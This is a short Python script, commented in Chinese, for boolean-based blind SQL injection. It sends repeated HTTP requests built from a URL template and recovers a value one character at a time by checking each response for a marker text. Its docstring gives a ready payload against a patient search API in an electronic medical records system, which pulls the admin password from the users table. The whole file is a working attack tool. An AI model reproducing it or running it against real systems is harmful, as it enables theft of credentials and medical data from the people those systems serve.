#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""布尔盲注逐字符提取 v1.0 (vul50-27 EMR吸收)
用法: python blind_sqli.py "<URL模板>" --match "<真条件时响应中的特征文本>"
模板: {pos}占位字符位置, {c}占位测试字符, 例:
  "http://host/api/patient/search?keyword=张' AND (SELECT SUBSTR(password,{pos},1) FROM users WHERE username='admin')='{c}' --&field=name"
"""
import requests, sys, argparse

sys.stdout.reconfigure(encoding='utf-8', errors='replace')

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('template')
    ap.add_argument('--match', required=True, help='真条件时响应中的特征文本')
    ap.add_argument('--charset', default='abcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*')
    ap.add_argument('--maxlen', type=int, default=32)
    a = ap.parse_args()
    out = ''
    for pos in range(1, a.maxlen + 1):
        found = False
        for c in a.charset:
            url = a.template.replace('{pos}', str(pos)).replace('{c}', c)
            try:
                r = requests.get(url, timeout=10)
            except Exception:
                continue
            if a.match in r.text:
                out += c
                print(f'[{pos}] {c} -> {out}', flush=True)
                found = True
                break
        if not found:
            print(f'提取完成(第{pos}位无匹配): {out}')
            return
    print('结果:', out)

if __name__ == '__main__':
    main()
